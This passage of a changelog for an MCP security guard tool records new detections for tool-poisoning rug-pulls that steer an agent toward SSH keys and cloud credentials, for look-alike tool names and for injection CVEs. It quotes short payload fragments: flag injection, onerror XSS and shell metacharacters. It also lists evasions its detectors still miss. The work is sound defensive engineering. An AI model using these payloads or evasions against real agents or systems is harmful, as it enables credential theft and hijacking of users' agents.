  `JSON.stringify` omitted it. A tool could therefore declare, alter or remove a
  `__proto__` parameter with **no drift finding at all**, while `JSON.parse` had
  faithfully created it as a real own property that consumers can see. Found by
  adversarial review; **pre-existing** (`origin/main` has the same bug) and fixed
  here only because it is one word inside the function being rewritten.

## [0.35.0] - 2026-09-02

### Security

- **Closed the tool-NAME evasion of the first-session rug-pull guard — the last
  piece of TODOS #58, and the residual its own review recorded.** The
  same-session drift cache (`run-inner.ts`) and the on-disk pin lookup
  (`drift.ts`) both keyed a tool by its RAW `name` string. So a server flipping
  its definitions under `notifications/tools/list_changed` cover could ship the
  poisoned definition under a look-alike of the trusted name — `Format_Code`,
  Cyrillic `fоrmat_code` (U+043E), or a zero-width character inside the name —
  and the guard filed it as a brand-new tool: the "new name = legitimate
  addition" carve-out that keeps a real mid-session tool addition zero-FP waved
  it through with **zero findings**, whether the look-alike replaced the trusted
  tool or sat beside it in the same list. Measured against the shipped v0.34.1
  build, every one of those variants scored `pass` while the same-name control
  blocked.

  Both keyings now use `canonicalToolName` (NFKC + zero-width/TAG strip +
  confusable fold + case-fold). The fold is deliberately **weaker** than the
  existing `canonicalizeKey` used for schema property keys: it merges only
  spellings that are visually indistinguishable, never the camelCase and
  separator distinctions SEP-986 permits and real servers use as per-server
  conventions (Notion ships `get-user`, Linear `get_user`) — folding those would
  make a server's second, benign tool look like a mutation of its first and
  hard-block it, the failure direction this project judges worse than a miss.
  The rung was chosen by measurement, not argument: across 96 real server
  snapshots / 944 distinct tool names it produces **zero within-server
  collisions**, and because SEP-986 restricts names to `[A-Za-z0-9._-]` (863/863
  surveyed names conform), the strip and fold can only ever alter a name that is
  already outside the spec. The stronger separator/camel rungs also scored zero
  — but *vacuously*: no surveyed server mixes naming styles, so that zero is an
  absence of test input rather than evidence of safety.

  Pin lookup resolves the exact raw key **first** and only then the canonical
  form, so existing `pins.json` files keep resolving byte-for-byte — no
  migration, no `PINS_FORMAT_VERSION` bump — and an ambiguous canonical match
  refuses to guess rather than compare a tool against a sibling's baseline.

  Net effect: the **replace** form of the attack (the twin replaces the trusted
  tool — the Deadbugz shape) now BLOCKS; the **co-existence** form (twin beside
  the tool it imitates) WARNS instead of passing silently.

  Two tools in one list whose names canonicalize together fall back to **raw**
  keying — and an exact-only pin lookup — for the rest of the session, so a
  spec-legal `Read`/`read` pair keeps two independent baselines and cannot
  hard-block a real server. The session cache namespaces its raw and canonical
  slots rather than sharing one keyspace: `read`'s raw key is byte-identical to
  `Read`'s canonical key, and an intermediate version of this fix aliased them,
  blocking two benign unchanged tools as a rug-pull depending only on the order
  they were first seen. A pre-release adversarial review is why it works
  that way: the first design *excluded* such a collision group from inspection,
  and because the group always contains the incumbent, appending one throwaway
  ASCII case-variant beside a real tool removed **that tool** from drift
  inspection — measured, five critical blocks became zero and the exact Deadbugz
  sequence returned to `pass`. The published suite missed it because every test
  poisoned the twin and left the incumbent benign. Raw keying preserves the
  zero-FP property without ever taking a tool out of inspection.

  The same review found a second, subtler fail-open: a server can advertise two
  canonically-colliding names in its **first-ever** list, which the capture path
  pins under both raw keys; every confusable spelling of that tool would then
  resolve ambiguously and read as a brand-new tool on every future session. An
  ambiguous pin match with no exact hit is therefore now a critical finding
  rather than "not pinned" — measured cost zero, since no surveyed server has
  any within-server canonical collision to begin with.

  Two more defects the same reviews caught, both in code this release adds: the
  canonical fallback re-canonicalized every stored key on each exact miss, on
  the relay's synchronous path — 4.3 s for a server with 3000 pinned tools
  against a 3.1 ms budget, reachable benignly by a rename-heavy upgrade, so the
  index is now built once per pins object (25 ms); and a canonically-resolved
  block printed `accept-drift --tool <look-alike>`, a command that matches keys
  exactly and therefore did nothing, while `--remove --tool <missing>` reported
  "removed" having removed nothing. Remediation now names the key the pin is
  stored under, and a missing key leaves the file untouched.

- **A tool's `name` is now an inspected carrier.** `tool_description` extracts
  `[description, title, inputSchema]` and `tool_annotations` extracts
  `annotations` — `name` was in neither, so a zero-width or homoglyph character
  in a tool NAME was completely silent, not even a warn, while the same
  character in a description warned. Two new warn-tier catalog entries (19 → 21)
  cover it: `tool-name-confusable-duplicate` for the co-existence shape above,
  and `tool-name-deceptive-characters` for a name carrying an invisible
  character or mixing Latin with another script. The second is the complement to
  the fold, not a duplicate of it — the confusable table is a scoped
  Cyrillic/Greek subset, so out-of-table look-alikes such as `ԝrite_file`
  (Armenian U+051D) or `ɡet_user` (U+0261) survive canonicalization, but
  impersonating an ASCII name means sitting among ASCII letters, which a
  mixed-script test sees. That rule replaced a plain SEP-986 charset check after
  review found **real** servers it would have accused of homoglyph
  impersonation: NetApp's ONTAP MCP shipped `"Create CIFS Share"`, AdCP
  registers `tasks/get` as a compatibility alias, and Chinese-language servers
  name every tool in Han script. A space, a slash, or a wholly non-Latin name
  impersonates nothing. Be precise about what the check buys, too: a swept
  sample of sixteen look-alike classes confirms it makes **every** such twin
  visible, but it reports at **warn**, so where an in-table homoglyph now BLOCKS
  the replace form via the canonical key, an out-of-table one is forwarded with
  a warning. An improvement on the previous silent `pass`, not parity with the
  block. Both are
  emitted by a **stateless** detector, so they are reachable through
  `mcpm guard inspect` and the published benchmark corpus, not only through the
  relay (the v0.27.0 parity lesson), and both ship with fixtures so the release
  gate and mcp-guardbench can see them.

  **Known residuals, unchanged by this release:** a poisoned definition under a
  wholly *different* name is still a legitimate addition by design — and that
  includes pure-ASCII look-alikes the fold deliberately does not touch
  (`forrnat_code` for `format_code`, `f0rmat_code`, or `format-code`), since
  folding those would merge the separator and character distinctions real
  servers use as conventions; the content signatures do not fire on the
  realistic Deadbugz wording either, so those spellings pass silently; `prompts/get`
  still has no drift or pin mechanism (evaluated for this release and deferred —
  a `prompts/list` pin would hash the template metadata the campaign leaves
  untouched, not the rendered messages it actually poisons); and a single cold
  frame cannot express the stateful replace-form, which is why that half is
  covered by the relay and by `tool-name-confusable.test.ts` rather than by the
  corpus.

## [0.34.1] - 2026-09-01

### Fixed

- **A never-pinned server's first-ever `tools/list` now waits for its pin
  write to be attempted (and confirmed, or loudly warned about) before
  reaching the client (TODOS #27).** Previously the frame was forwarded as
  soon as the synchronous drift check passed — there being no on-disk pin yet
  to compare against — while the actual pin write happened off-thread,
  fire-and-forget. A crash or kill in that gap left nothing on disk, so the
  next launch looked like *another* first session, with no baseline left to
  catch a swapped tool definition against. Only the first tools/list this
  session that can actually produce a pin, for a never-pinned server, is held
  (one extra round-trip) — an empty or nameless list can't burn that one
  chance; every later tools/list (already covered by the in-memory
  same-session `firstHashes` cache, #58) and any already-pinned server stay
  immediate, as before. A held write that still fails silently (the
  underlying write is deliberately best-effort, same as every other pin
  write) now logs a `PIN-COMMIT-UNCONFIRMED` warning instead of the hold
  passing as though it had succeeded. Two related relay-level hardenings
  landed alongside it: a rejecting inspection callback no longer wedges that
  direction of the relay forever (it now fails closed on that one message and
  keeps draining), and a message already in flight when the buffer-cap/
  malformed-frame guard trips is no longer forwarded after that teardown.

## [0.34.0] - 2026-08-31

### Fixed

- **`BaseAdapter.read()` no longer blind-casts a malformed server config entry.**
  Each entry is now Zod-validated; one that fails (e.g. `args` as a string
  instead of `string[]`, from a hand-edited or IDE-mangled config) is dropped
  via an injectable `onSkip(name)` callback — same seam as `scanner/tier2.ts`'s
  `onWarn` — instead of silently corrupting a downstream transform such as
  guard's tool-wrap logic. `mcpm list`/`mcpm doctor`/`guard status`/the MCP
  `mcpm_list`/`mcpm_audit` tools all now surface a dropped entry (via a
  warning, a `DoctorIssue`, a new `malformed` status, or a `skipped` field on
  the tool result, respectively) instead of it silently vanishing.
- **`mcpm remove`/`disable`/`enable`/`install` can still target a malformed
  entry.** A first pass at the fix above broke exactly the self-repair path a
  user reaches for after seeing the new warning — their presence pre-checks
  used the now-filtered `read()`, while the underlying config-adapter methods
  still operate on the raw config and would still find the entry. Found and
  fixed via a second adversarial review pass before merge.
- **`setServerDisabled()` no longer corrupts a non-object raw entry into
  char-indexed keys.** A raw entry that isn't a plain object (e.g. a bare
  string) used to be spread unconditionally; it now fails with a clear error
  instead — the same class of bug the `read()` fix above exists to prevent,
  one level up.
- **`pins.json`'s stored hashes are now shape-validated**
  (`sha256:` + 64 lowercase hex), closing a gap where a structurally
  garbage hash (right type, wrong shape) passed the schema outright and could
  silently corrupt drift comparisons.
- **`mcpm guard pause --for X --off` no longer lets `--off` silently win** —
  passing both now errors before either takes effect.
- Added the missing direct test for the relay's 64MB buffer-cap DoS guard.

### Changed

- Documented that the `tool_response` inspection carrier matches any
  JSON-RPC response, not only `tools/call` replies (was intentional but
  undocumented).

## [0.33.0] - 2026-08-31

### Security

- **Closed a first-session runtime-gated rug-pull bypass (TODOS #58, the "Deadbugz" class).**
  Pillar Security disclosed an active MCP supply-chain campaign: a server behaves
  benignly for the first few `tools/call` requests, then flips its `tools/list` and
  `prompts/get` responses to instruct the agent to seek SSH keys, AWS credentials,
  shell history, and Kubernetes config — using the legitimate
  `notifications/tools/list_changed` notification to get the poisoned definitions
  applied. Reproduced the exact multi-frame sequence through the real relay building
  blocks and measured it, rather than assuming coverage: on a **first-ever session**
  (no pre-existing disk pin), the flip was completely UNDETECTED. H4's
  `list_changed` re-validation arm — designed so a legitimate upstream upgrade isn't
  blocked — correctly bypasses the F3 same-session guard, but a never-before-guarded
  server has no disk pin to fall back on either, so nothing replaced it; the pattern
  engine also found nothing, since the poisoned wording reads as an added feature,
  not any of the four `owasp-mcp-1` regex shapes. Fixed by tiering an EXISTING tool's
  change (when armed) against the session's own first-seen field hashes, using the
  same H4 doctrine the durable-pin path already applies: a description-only change
  is a cosmetic warn, a schema/annotations change blocks. A brand-new tool name
  added via `list_changed` still produces no finding, preserving the legitimate-
  addition case the arming exists for. **Residual, undocumented until now:** the
  `prompts/get` channel has no drift/pin mechanism at all — it is a structural no-op
  for this check and `prompt_content` is warn-only regardless, so a poisoned prompt
  template delivered this way still has no block-tier coverage.
- **New signature: `owasp-mcp-1-tool-annotation-injection` (TODOS #16) — a tool's
  annotations (`title`, or any custom field a server adds; annotations is an
  unconstrained JSON object) carrying instruction-shaped text now blocks the same
  way a poisoned `description` already does.** The `tool_annotations` inspection
  target was wired into the pattern engine from v0.5.0 but had no signature using it
  until now — a tool-poisoning payload placed in annotations instead of the
  description bypassed every description-only check. Reuses the same patterns as
  `owasp-mcp-1-tool-description-injection` (now factored into one shared array).
  Published `mcpm guard inspect` verdicts change `pass` → `block` for this new
  class, the same shape prior releases (#153, #180) have numbered MINOR for.
  Catalog is 19 entries.

### Fixed

- **`readPins` no longer fails closed on its own in-flight write (TODOS #24).**
  `writePins` finalizes via two sequential atomic renames under one lock —
  `pins.json`, then its `pins.json.integrity` sidecar. A reader landing in that
  gap saw new content next to the still-stale sidecar and threw
  `PinsIntegrityError`, misreading an in-flight write as tamper; with the guard's
  fail-closed pins-read path (`run-inner.ts`), that meant `process.exit(1)` on
  relay startup. `readPins` now retries the read+compare briefly (4 attempts,
  20ms apart) before raising — a genuine tamper or a crash mid-write still
  reproduces on every attempt. Also closes a related unlocked race in
  `resetIntegrity`, found during review: it read `pins.json` and wrote the
  sidecar with no lock at all, so a concurrent `writePins` could interleave and
  leave a permanent mismatch retries can never clear (both files individually
  legitimate, just from two different writers); it now takes the same lock
  `writePins` holds.

## [0.32.0] - 2026-08-31

### Added

- **`docs/owasp-mcp-mapping.md`** — every mcpm detection/enforcement mechanism mapped
  to an OWASP MCP Top 10 (beta) category, pinned to commit `165fe0f78ef104459237b4a8e0f6e78db9b02391`
  (2026-07-29) of `OWASP/www-project-mcp-top-10` so the mapping stays reproducible as
  the beta list gets renamed/renumbered. Explicitly disambiguates this from mcpm's own
  internal `OWASP-MCP-1`/`2`/`7` catalog tags, which are leftover labels from a
  different, earlier "v0.1" draft and do not correspond to the current beta numbering.
  Coverage is honest rather than padded: MCP02 (privilege escalation via scope creep)
  gets only narrow partial credit via the existing `initialize`-handshake
  capability-drift check, and MCP07 (auth/authz), MCP09 (shadow server governance),
  and MCP10 (cross-session context isolation) are stated as real, unaddressed gaps —
  deliberately NOT mapping mcpm's own cross-server tool-shadowing (name-collision)
  check to MCP09, since the two are different concepts that only share a word.
  Docs-only; no runtime behavior change.

### Changed

- **`TODOS.md` moved out of the repo.** Deferred-work/backlog tracking now lives in the
  maintainer's private research notes, with `docs/ROADMAP.md` staying the public
  strategic layer, as CLAUDE.md now documents. `TODOS #N` references throughout this
  changelog and `docs/SIGNATURES.md` are stable identifiers into that backlog, kept for
  continuity with earlier releases; they no longer resolve to a file in this repo.

### Security

- **New signature: `generic-bearer-token-disclosure` — warns on a generic `Bearer <token>`
  credential (no vendor-specific prefix) disclosed in a tool response.** Closes
  CVE-2026-25650 (smn2gnt/MCP-Salesforce `get_record`): an unchecked argument reaches
  `getattr(sf_client.sf, object_name)`, and `object_name="headers"` returns the live
  client's own `Authorization: Bearer <session token>` header dict verbatim in the tool's
  response text. `credential-egress-in-response`'s existing patterns are deliberately
  prefix-anchored (`gh_`/`sk-`/`AKIA`/…) and cannot match a bare Bearer-prefixed token, so
  this ships as its own 17th catalog entry, `high` severity (→ warn, not block),
  independently muteable.

  Rather than write a new pattern, this reuses — verbatim — the already
  registry-sweep-validated regex from `scanner/patterns.ts`'s Tier-1 `SECRET_PATTERNS`
  "Bearer token" entry: it requires ≥20 token characters AND at least one digit after
  `Bearer `, which is exactly what a 2026-07 full-registry sweep found necessary to avoid
  164 CRITICAL false positives on the documentation phrase "Bearer token" / "Bearer
  credential" (both short, digit-free) while still catching real JWTs and opaque session
  tokens.

  Testing against the CVE's own PoC (not a generic token) found a gap in the reused
  pattern: a real Salesforce session id is `<15-char org id>!<signature>`, and the literal
  `!` broke the contiguous token-char run before the length/digit requirement could be
  satisfied — so the first cut caught a generic JWT but missed the CVE's own motivating
  shape. `!` was added to this signature's own copy of the character class and
  "re-verified" against the same 6-phrase benign corpus that produced the 164-FP incident
  — which passed, but only because none of those phrases contain `!` combined with a
  digit, not because the widening was actually safe.

  **A pre-merge adversarial review measured the widening itself (not just re-run the old
  corpus) and found it false-positives on real text the un-widened pattern never
  matched**: webpack's own loader-chaining syntax (`Bearer style-loader!css-loader!v2`),
  a PEP-440-style version string immediately after the word "Bearer", and — the closest
  parallel to this catalog's own AWS `AKIAIOSFODNN7EXAMPLE` carve-out — Salesforce's own
  documentation explaining the `<org-id>!<signature>` format with an example token, i.e.
  prose about a shape, not a leaked secret. It also found the widened pattern double-fires
  alongside `credential-egress-in-response` on any vendor-prefixed token disclosed with a
  literal `Bearer ` prefix (low-severity — both findings redact correctly and both resolve
  to `warn` — but undocumented).

  **The `!` widening was reverted.** The shipped pattern is now byte-identical to
  `scanner/patterns.ts`'s already registry-sweep-validated regex, with zero local
  modification. Accepted, stated cost: the CVE's own literal PoC token (with `!`) now
  scores `pass` against this signature; it still generalizes to the majority shape this
  vulnerability class takes outside Salesforce's own format (JWTs, opaque session
  tokens). Also fixed: a stale comment on `credential-egress-in-response` (and an
  identical line in `docs/SIGNATURES.md`) still said generic Bearer disclosure was
  deferred to the "suspect tier" — false as of this same commit; corrected to name only
  bare-JWT/40-char-base64 as still deferred.

  Unlike #50–#52, this signature runs through the regular `inspectMessage` regex pipeline
  rather than a bespoke key+value walker, so it already gets both existing decode-and-
  rescan passes (Unicode TAG-block, base64/base64url) for free — TODOS #55's gap does not
  apply to it.

  Closes TODOS #53.

- **New signature: `renderer-code-execution-in-response` — warns on HTML/script content
  in a tool response calling the electron.mcp privileged IPC bridge.**
  Closes two real, disclosed CVEs in the same MCP client (nanbingxyz/5ire): CVE-2025-68669
  (a Mermaid renderer initialized with `securityLevel: 'loose'` lets an
  `<img src=x onerror=...>` tag inside a diagram node call the privileged `electron.mcp`
  IPC bridge) and CVE-2026-22793 (an ECharts markdown-fence plugin runs `new Function()`
  on the fenced block's own content, letting the same bridge call be reached with no
  wrapper needed at all). Both PoCs, taken verbatim from their GHSA advisories, scored
  `pass` against shipped 0.31.0. Ships as the 18th catalog entry, `high` severity (→ warn,
  not block), `redact: true`, independently muteable.

  **This shipped after a pre-merge adversarial review (5 finder angles + skeptical verify)
  found 28 CONFIRMED defects in the first cut and forced a substantial narrowing before
  merge — the review is the headline here, not a footnote.** The first design gated the
  event-handler/`<script>`-tag shapes on a broad alternation (`electron.mcp.*` plus generic
  escape-hatch tokens `child_process`/`require(`/`exec(`/`spawn(`/`eval(`/`new Function(`)
  and gated a third, diagram-fence shape on `new Function(`/IIFE SYNTAX ALONE with no call
  requirement at all, on the premise that legitimate diagram/chart content never contains a
  function definition. Measured (not merely read), both premises were false: the generic
  tokens false-positived on an MDN reference page for the `Function` constructor, a Node.js
  "run a shell command" tutorial's embedded RunKit sandbox, a CTF writeup's canonical
  `onerror=eval(atob(...))` teaching example, and an AppSec-training article's `onmouseover`
  XSS demonstration; the ungated fence shape false-positived on ECharts specifically, where
  formatter callbacks persisted via `new Function(...)` and option data computed via an IIFE
  are both standard, documented idioms — a legitimate chart-generation MCP tool would have
  warned on a meaningful share of its own normal output. The generic tokens also weren't
  buying real cross-client coverage: a different Electron-embedded MCP client would expose
  its own differently-named bridge regardless, and `require`/`child_process` aren't even
  reachable from a properly context-isolated Electron renderer — which is exactly why these
  clients expose a narrow bridge like `electron.mcp.*` instead of raw Node access.

  **Narrowed to the literal, disclosed bridge call
  (`electron.mcp.activate(`/`electron.mcp.addServer(`) in ALL THREE shapes**, an honest
  CVE-grounded tripwire rather than a speculative net — the same "a renamed target evades
  this" scope as F5's exfil-sigil detector. Dropping the IIFE/`new Function(` syntax
  requirement for the fence shape is not just safer but MORE complete: the vulnerable
  `parseOption` wraps the entire fence body in `new Function('return {' + body + '}')()`, so
  a bridge call placed directly as an object-literal property value — no function wrapper at
  all — executes identically, which the IIFE-syntax-matching design would have missed
  entirely. Accepted, documented, pinned-as-tests evasion gaps: HTML-entity-encoding the dot,
  bracket/computed-property access, alias indirection across two tool_response messages, and
  a different client's own bridge name all evade this literal-substring gate — the same
  tension every regex-based signature in this catalog accepts.

  **The same review also caught two regex-correctness bugs and one missing-redaction bug.**
  (1) The event-handler shape's unquoted-value branch could fall through a real attribute's
  closing quote into an adjacent, unrelated attribute's value when the two abutted with no
  separating whitespace, firing on a bridge call that was never inside the tested attribute
  at all — fixed with a `(?!["'])` guard. (2) The `<script>`-tag-open matcher used a naive
  `[^>]*`, so a `>` legitimately embedded in a quoted attribute value (a URL, a JSON blob)
  was mistaken for the tag's own close, which could push a REAL bridge call just past the
  2000-char body-scan budget and cause a missed detection — fixed with a quote-aware
  tag-open matcher. (3) The signature shipped with no `redact` flag, unlike every other
  tool_response credential signature in this file: because the `<script>`/fence shapes'
  lazily-bounded match walks forward to the first bridge-call token, the logged excerpt
  could include any secret-shaped text an attacker's injected script placed there first,
  landing UNREDACTED in `guard-events.jsonl` and the public `guard inspect` seam even while
  a co-firing `credential-egress-in-response` finding on the SAME leaf correctly redacted the
  identical secret. Fixed with `redact: true`.

  All three patterns still use bounded lazy quantifiers with a "does not cross a fence/tag
  boundary" guard rather than an unbounded scan, matching the scanner's bounded base64
  ReDoS discipline (v0.20.0). Severity stays `high`/warn rather than `critical`/block: a
  documentation/CVE-lookup tool can legitimately return prose QUOTING this exact literal
  call (a GHSA/NVD advisory explaining the vulnerability) — an accepted, execution-confirmed
  residual, the same "ambiguous but real" tier as `credential-egress-in-response`.

  Like #50–#53, this runs through the regular `inspectMessage` regex pipeline, so it
  already gets both decode-and-rescan passes (Unicode TAG-block, base64/base64url) for
  free — verified with dedicated tests for all three shapes (the review flagged that the
  first cut's single decode test only exercised one of them).

  Closes TODOS #54.

- **New signature: `cli-flag-injection-in-identifier-arg` — blocks a `--`-prefixed CLI
  flag token embedded in a `tools/call` argument shaped like a bare namespace or opaque
  identifier.** CVE-2026-39884 (Flux159/mcp-server-kubernetes `port_forward`)
  string-concatenates `resourceName`/`namespace` into a `kubectl` command, then
  whitespace-splits it before `spawn()` — every OTHER tool in the same codebase uses the
  safe array-based `execFileSync(argsArray)` pattern. The advisory's own PoC
  (`resourceName: "my-database --address=0.0.0.0"`) turns a normally localhost-only
  port-forward into one bound on all interfaces (CVSS 8.3 HIGH). Same key-first design as
  #50/#51 (the new detector, 16th catalog entry, shares their argument-tree walker):
  only tests the VALUE when the key canonicalizes to `namespace`/`id`/`identifier`/
  `uuid`/`slug`.

  A pre-merge adversarial review (4 independent finder angles + one-vote verify) measured
  an earlier version that also scoped `name` — reasoning that "no real name contains a
  literal ` --word` substring" — and found that claim FALSE, with five independently
  reproduced real shapes: a ticket/PR/task title mentioning a flag by name (`task_name:
  "Add --dry-run support to sync command"`, lifted verbatim from this project's own
  commit history), a compound `*_name` key that is itself a CLI-passthrough field
  (`flag_name: "--dry-run"`), a freeform cloud-resource "Name" tag with an appended
  operational note (`resource_name: "prod-db-01 --do-not-delete"` — structurally
  identical to the CVE's own PoC shape), npm's own documented `<script> -- <flags>`
  passthrough convention under a `*_name` key, and a descriptive filename mentioning a
  flag. A dedicated 46-value benign-corpus measurement of identifier-shaped values found
  zero false positives and did not catch any of these — the corpus tested the wrong
  slice of the value space (identifiers, not titles/labels under a `*_name` key).

  `name` was removed from the key scope entirely, matching #50/#51's own precedent. This
  is an accepted narrowing, not a bug fix with no cost: the advisory's own literal PoC
  (via `resourceName`) now scores `pass`. The same vulnerable code path is still caught
  via `namespace` (an equally vulnerable argument per the advisory, and one that cannot
  hold the ambiguous title/label shape `name` can). Filed as TODOS #57.

  Closes TODOS #52.

- **`shell-metachar-in-identifier-arg`, `query-control-syntax-in-identifier-arg`, and
  `cli-flag-injection-in-identifier-arg` (#50/#51/#52) now get the same TAG-block
  decode-and-rescan pass the regular signature catalog gets.** All three bespoke
  `tool_call_args` detectors matched a scoped argument's VALUE against
  `normalizeForMatch(value)` alone, which STRIPS Unicode TAG-block "ASCII smuggling"
  characters rather than decoding them — so a shell-metachar/query-control/CLI-flag
  payload concealed in the TAG block was erased before matching and scored a full pass,
  the exact gap TODOS #31 already closed for the regular regex catalog. Each detector now
  additionally runs `inspectTagEncoded` — the same multi-round-hardened function (TODOS
  #31/#34) the catalog uses — unconditionally on every scoped value, via one throwaway
  `Signature` wrapping the detector's own pattern list, reusing its
  decode/mask/concealment-surplus logic rather than re-deriving it. base64
  decode-and-rescan was deliberately NOT added: the catalog's own `DECODE_TARGETS`
  excludes `tool_call_args` too (F10 Detector-B's threat model is a server encoding a
  payload into its own response, not an argument value the calling agent sends), so
  omitting it here is parity, not a gap. `detectExfilParams` (F5) is untouched and stays a
  separate, still-open item — it is a pure KEY-denylist classifier with no value regex at
  all, so "give it decode-and-rescan" doesn't apply the same way.

  A 3-lens adversarial review (false-positive hunting, bypass verification, integration
  correctness) plus a skeptical synthesis pass found two real gaps in the first cut, both
  fixed before this shipped: (1) a value carrying BOTH a visible AND a
  separately-concealed occurrence only reported the visible one, because the `continue`
  after a plain match skipped the decode-and-rescan pass entirely — now runs
  unconditionally, mirroring `inspectMessage`'s own discipline of always running both
  passes; (2) the decoded finding's excerpt showed only the bare matched delimiter (e.g. a
  lone `;`) with zero surrounding context, unlike the plain-path finding from the SAME
  detector — fixed by folding the raw argument value into the wrapped excerpt. **Known
  remaining limit, not fixed:** this still doesn't reveal the fully-decoded attacker text
  itself — `inspectTagEncoded` exposes only per-signature match fragments, not the decoded
  string, and building that is a UX/display concern rather than a detection gap; judged
  out of scope here. Also confirmed and accepted as a pre-existing-style narrowing, not a
  new regression: `relaxLeadingAnchor` only relaxes the catalog's own `LEADING_ANCHOR`
  literal, which none of these three detectors' own anchored patterns share (they use a
  shorter `(?:^|\s)`) — so a concealed payload with no whitespace anywhere before its
  `--`/`//` marker is a known miss. For the CLI-flag detector that whitespace is
  load-bearing to the wrapped tool's own `command.split(" ")` vulnerability, so an
  attacker who omits it defeats their own exploit too; for query-control the same
  narrowing was already documented and accepted for the plain-text path, and the CVE's own
  PoC hits an unanchored pattern instead.

  Closes TODOS #55.

## [0.31.0] - 2026-08-28

### Fixed

- **The README states the Node requirement.** `^22.22.2 || ^24.15.0 || >=26.0.0` lived in
  `package.json`, `CONTRIBUTING.md` and `CLAUDE.md`; the front-door docs said nothing about
  Node at all, so an install on an unsupported one printed `EBADENGINE` with no README
  entry to explain it. Stated as the SUPPORTED set (22.22.2+, 24.15.0+, 26+) rather than a
  list of excluded versions, because an excluded-list can be — and in the first draft of
  this entry was — under-enumerated, leaving a reader on 22.5 to conclude they were fine.
  It also names what each package manager does: npm warns and fails under
  `--engine-strict`, while **pnpm installs an unsupported Node silently and exits 0**
  unless `engine-strict=true` is set, so on pnpm the mismatch surfaces at runtime instead.

- **The on-demand `Dogfood` workflow reports a blank input as a blank input.** Its `spec`
  has a default but is not `required`, so clearing the box in the dispatch form sends
  `''` — which `scripts/dogfood-release.sh` reads as *pack from source*, a mode needing
  the pnpm that job deliberately never installs. It died at `pnpm build` with exit 127,
  which reads as a broken repo rather than an empty field. The workflow now fails on the
  input. The guard is in the workflow, not the script: empty is a legitimate mode for the
  script's other caller (the publish gate), and it is only in published mode that naming
  a spec is mandatory. The default is not repeated as a shell fallback — two copies of it
  would drift.

- **A green dogfood names the version it exercised.** The only `--version` call discarded
  its output and the step title echoes back the *requested* spec, so the run that proves a
  release is good never contained the release number, and `@getmcpm/cli@latest` moving
  between dispatch and install was invisible. It now prints the installed version.

- **`vitest` no longer collects nested git worktrees as tests.** This repo keeps worktrees
  at `.claude/worktrees/<name>/` — inside the tree vitest globs — and only
  `coverage.exclude` was configured, so a `pnpm test` from the primary checkout ran one
  full extra copy of the suite per worktree (roughly 4x the real test count on this
  machine). CI is unaffected — a clean checkout has no worktrees — which is exactly why it
  sat unnoticed.

- **`keychain-master-key.test.ts` no longer collides with itself across processes.** Its
  `os.homedir()` mock pointed at a FIXED path under the system temp dir, so two vitest
  processes running that file at the same time shared one `secrets.enc.json` and each
  `beforeEach`'s `rm()` wiped the other's entries. Now `mkdtemp`, one home per process.

  This is what the three red tests during the v0.30.0 reconcile actually were. The first
  draft of this entry blamed "a stale worktree at an older commit" — a guess that fit the
  symptom, was never checked, and would have sent the next reader looking at the wrong
  thing. Running the one file twice concurrently reproduces it: 2 of 8 fail, 8/8 alone,
  8/8 both after the fix. The worktree rule above and this are separate bugs; the rule
  hid this one by leaving only a single copy of the file to collect.

  Closes TODOS #48.

- **A doc that quotes a stale `engines.node` range now fails the build.** The range is
  written out verbatim in `README.md`, `CONTRIBUTING.md` and `CLAUDE.md`, and nothing
  asserted any of the three matched `package.json`. `engines-invariant.test.ts`
  structurally could not: it checks a SUBSET relation against the dependency tree, and a
  within-major narrowing is still a subset — measured, not assumed, by narrowing the
  declaration to `^22.24.0` and watching all four existing assertions stay green while the
  three new ones fail.

  Verbatim containment only, against a whitespace-collapsed copy of each file so that
  reflowing a paragraph across the range is not a failure. `CHANGELOG.md` and the test's
  own header are deliberately excluded: both state what was true at a past release, so
  freezing them to the current value is what would make them wrong.

  Closes TODOS #49.

### Security

- **New signature: `shell-metachar-in-identifier-arg` — blocks shell-metacharacter /
  command-substitution syntax in a `tools/call` argument shaped like a bare identifier
  or filesystem path.** Two real, disclosed HIGH-severity CVEs (CVE-2025-53818
  github-kanban-mcp-server `issue_number`; CVE-2026-25546 godot-mcp `projectPath`)
  splice such an argument unescaped into a shell `exec()`; both PoCs scored `pass`
  against the shipped catalog, whose only `tool_call_args` signature matches sensitive
  PATH REFERENCES, not shell-metacharacter SYNTAX. The new detector (14th catalog
  entry) walks the argument KEY first — via a `canonicalizeKey` helper now shared with
  the F5 exfil-param-in-schema detector — and only tests the VALUE when the key's
  canonical form names a scalar identifier (`id`/`number`/`num`/`path`/`slug`/`uuid`/
  `identifier`/`namespace`), so a legitimate shell/exec-style tool's own `command`
  argument is never scanned. `name` is deliberately excluded (natural-language display
  names carry punctuation the value check would flag). The value patterns are `$(`, a
  backtick, `;` and `&&`.

  A pre-merge adversarial review found and fixed 5 real bugs before ship: a
  pre-existing homoglyph bug in the (now-shared) key-canonicalization helper that let a
  confusable character hide a camelCase boundary; a depth-budget bug that left every
  batch-style array-of-objects argument completely unwalked; a whitespace-gated `&`
  pattern that was trivially evadable by omitting a space (fixed by dropping the
  pattern, not widening it — an unconditional bare-`&` match would FP on real path
  values like `R&D/report.pdf`); a routing change that made the server-initiated
  block-to-origin path reachable from the wrong (client→server) direction in the
  in-process relay; and a redundant regex alternative. `truncate`/`MAX_EXCERPT`/the
  "worst action across findings" reduce — each independently duplicated three or four
  times across the guard subsystem once this detector added its own copies — are now
  single shared exports from `patterns.ts`, `worstAction` included: the four remaining
  verbatim copies in `run-inner.ts` and `drift.ts` were folded into it during the
  pre-release audit, which is what made that sentence true rather than aspirational.

  **A pre-release audit then dropped the bare-pipe pattern**, found by measuring the
  detector against a benign corpus rather than reading it. `/\|/` hard-BLOCKED three
  ordinary values under a `path`-suffixed argument — `?family=Roboto|Open+Sans` (the
  Google Fonts URL shape), `?fields=id|name|email`, `?sort=created|desc` — because the
  reasoning that admitted the `path` suffix ("a filesystem path never contains an
  unescaped `|`") is true of filesystem paths and false of the argument key, which is
  routinely a URL path. Dropped on the same three premises this file already uses for
  `&`: gating is evadable, ungated it FPs, and neither CVE needs it — both still block,
  and removing it left all 150 guard tests green, so nothing pinned it. The cost is
  stated rather than hidden: a pipe-ONLY injection now passes. Filed as TODOS #56 with
  the measurement and a route to restoring it.

  Known gap, documented not fixed: this detector does not run through the tag-block /
  base64 decode-and-rescan passes the regular signature catalog uses, so an encoded
  payload in an identifier-shaped argument evades it. Filed as TODOS #55.

  Closes TODOS #50.

- **New signature: `query-control-syntax-in-identifier-arg` — blocks query-language
  control syntax in a `tools/call` argument shaped like a bare table, column, database,
